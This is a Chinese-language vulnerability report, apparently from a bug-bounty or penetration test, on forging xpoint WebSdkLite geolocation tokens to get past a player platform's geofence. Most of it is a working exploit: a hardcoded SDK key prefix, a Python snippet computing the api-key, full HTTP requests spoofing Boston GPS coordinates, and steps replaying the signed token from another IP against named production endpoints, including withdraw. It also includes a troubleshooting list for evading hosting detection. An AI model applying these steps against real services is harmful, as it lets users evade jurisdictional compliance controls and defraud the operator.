# xpoint WebSdkLite 地理令牌伪造 → 目标 geolocation 围栏绕过

## 原理

xpoint 的 LITE（WebSdkLite）模式把"定位"折算成两件事：

1. 客户端自报的 `gpsItems`（经纬度 ± 精度 ± provider 名）；
2. 一个可离线计算的 `x-api-key = SHA1(<SDK 内硬编码前缀> + <CLIENT_ID>)` + `x-time` 毫秒时间戳。

服务端只做 api-key/时间戳校验，**不校验坐标真实性、不要求真实 GPS 硬件**；通过后返回
`status:"ALLOWED"`，并在响应头下发 RS256 的 `Xpoint-Jwt`（payload 内含 `data.ip`、`data.status`、`data.userId`）。

目标玩家后端拿到该第三方令牌后只校验：签名、有效期、令牌 userId == 登录用户 userId；
**不校验令牌 `ip` 声明与本次请求的实际来源 IP 是否一致**。

因此：任意自注册玩家 → 伪造一个美国坐标 → 换到 ALLOWED 令牌 → 在任意出口带令牌通过
`/player/geolocation/check`，地理围栏挑战被跳过。

## 前置条件

1. 目标站点玩家可自助注册，拿到 **userUUID + sessionToken**。
   （本环境链路：`GET /player/session/authconfig?userType=player` 取 Firebase web apiKey →
   `POST https://identitytoolkit.googleapis.com/v1/accounts:signUp?key=<apiKey>` →
   `POST /player/account/register` → `POST /player/session/open`）
2. 一个被 xpoint 判为**非 Hosting** 的出口。实测 US 住宅/ISP 出口可用（例：207.228.202.193）；
   机房/DC 出口会被判 `code 3005 "detected as Hosting"`。
3. 一个能访问目标生产 ALB 的出口。本例平台机房出口被 `awselb` 固定 403 拦，换 122.246.4.30:17981 可用。
   （两个出口可以不同 —— 这正是该漏洞的关键。）

## 复现步骤

### 0. 取 xpoint 客户端配置（无鉴权）

```http
POST https://routing.xpoint.tech/api/v1/clients/<CLIENT_ID> HTTP/1.1
Content-Type: application/json
```

返回里关注 `features.stand`（可用 location-check 主机，本例 `[virginia-xp32, oregon-xp32, ohio-xp32]`）
与 `check-api-v2` 相关主机名。

### 1. 计算 api-key

```python
import hashlib, time
CLIENT_ID = "<CLIENT_ID>"          # 例：peakplay5937prod
PREFIX    = "O50rhDrqW6POa1jIDAKK^16"   # WebSdkLite 内硬编码前缀
api_key   = hashlib.sha1((PREFIX + CLIENT_ID).encode()).hexdigest()
x_time    = int(time.time() * 1000)
```

### 2. 伪造美国坐标，换取 ALLOWED 令牌

```http
POST https://virginia-xp32.xpoint.tech/location-check HTTP/1.1
content-type: application/json
x-api-key: <SHA1(PREFIX+CLIENT_ID)>
x-time: <now_ms>

{
  "checkContext": {
    "jsVersion": "5.5.0",
    "checkType": "FORCE",
    "clientId": "<CLIENT_ID>",
    "sdkMode": "WEB_SDK",
    "userId": "<SELF_USER_UUID>",
    "deviceId": "<任意uuid>",
    "platform": "UNKNOWN",
    "licenseType": "LITE",
    "requestId": "<任意uuid>"
  },
  "gpsItems": [{
    "accuracy": 8,
    "timestamp": <now_ms>,
    "latitudeE6": 42360100,
    "longitudeE6": -71058900,
    "adId": "unknown",
    "provider": "xpoint-lite"
  }]
}
```

成功响应：

```json
HTTP/1.1 200
Xpoint-Jwt: eyJhbGciOiJSUzI1NiIsImtpZCI6...

{"status":"ALLOWED","country":"USA","state":"MA",
 "jurisdictionArea":{"id":"usa,ma","detectedAutomatically":true},
 "expirationTime":1794111207191}
```

`42.360100 / -71.058900` = 波士顿；换成任意美国点皆可，坐标只影响 country/state 判定。

### 3. 用令牌打目标地理检查

```http
GET https://api.production.rubyscion.tech/player/geolocation/check HTTP/1.1
Authorization: Bearer <SELF_SESSION_TOKEN>
Site-Domain: play.peakplay.com
geolocation-token: <上一步 Xpoint-Jwt>
```

- 带令牌 → `HTTP 200`（0 字节）
- **不带令牌**对照 → `HTTP 401`
  ```json
  {"code":"challenge","type":"geolocation","provider":{"code":"xpoint","config":{"clientKey":"<CLIENT_ID>"}}}
  ```

### 4. 确认围栏确实被越过（而不是令牌被忽略）

```http
POST https://api.production.rubyscion.tech/player/withdraw HTTP/1.1
Authorization: Bearer <SELF_SESSION_TOKEN>
geolocation-token: <Xpoint-Jwt>

{"amount":100}
```

响应仍是 401，但**挑战类型变了**：

```json
{"code":"challenge","message":"Challenge must be completed to continue",
 "challenge":{"type":"kyc","action":"redemption",
              "provider":{"code":"sumsub","token":"_act-jwt-eyJhbGciOiJub25lIn0..."}}}
```

即请求已越过 geolocation 门，进入下一道 sumsub KYC 门 → 地理围栏绕过成立。

## 判据

| 现象 | 结论 |
|---|---|
| 第 2 步 200 + `status=ALLOWED` + 有 `Xpoint-Jwt` | 坐标伪造成功，令牌已签发 |
| 令牌内 `data.ip` = 出口 A，第 3 步实际从出口 B 发出仍 200 | **令牌未与来源 IP 绑定**（核心） |
| 第 3 步不带令牌 401 geolocation | 对照组有效，200 是令牌带来的 |
| 第 4 步 challenge.type 由 geolocation 变 kyc | 地理门被实际越过，非仅接口回 200 |
| 用**随机假 userId** 签发的 ALLOWED 令牌打第 3 步仍 401 geolocation | 目标只校验令牌 userId 与登录用户一致，不校验 ip |

## 失败原因速查

- `DENIED code 3005 "detected as Hosting"` —— 出口是机房/云，xpoint 判为 Hosting，换住宅/ISP 出口。
- `DENIED/4003 "Account has been flagged for potential fraud"` —— userId 被账号级风控；新注册账号首发通常 ALLOWED。
- 第 3 步 401 且 type 仍为 geolocation —— 令牌过期、userId 不匹配、或请求没带 `geolocation-token` 头（注意不是 `X-Geo-Packet`）。
- `awselb/2.0` 固定 403 —— 该出口被目标 ALB 拦，换出口（与 xpoint 出口可不同）。
- api-key 计算失败 401 —— 检查 `<SDK 前缀>` 是否与该版本 WebSdkLite 一致、CLIENT_ID 大小写、SHA1 是否小写十六进制。

## 影响

合规/地域限制控制被绕过（受限制司法辖区玩家可通过地域检查）。
本例提现仍被 sumsub KYC 硬门阻断，**未取得资金影响**，故定 medium。
若目标对 geolocation 之后无更强 KYC 门，则等价于完全绕过地域准入。
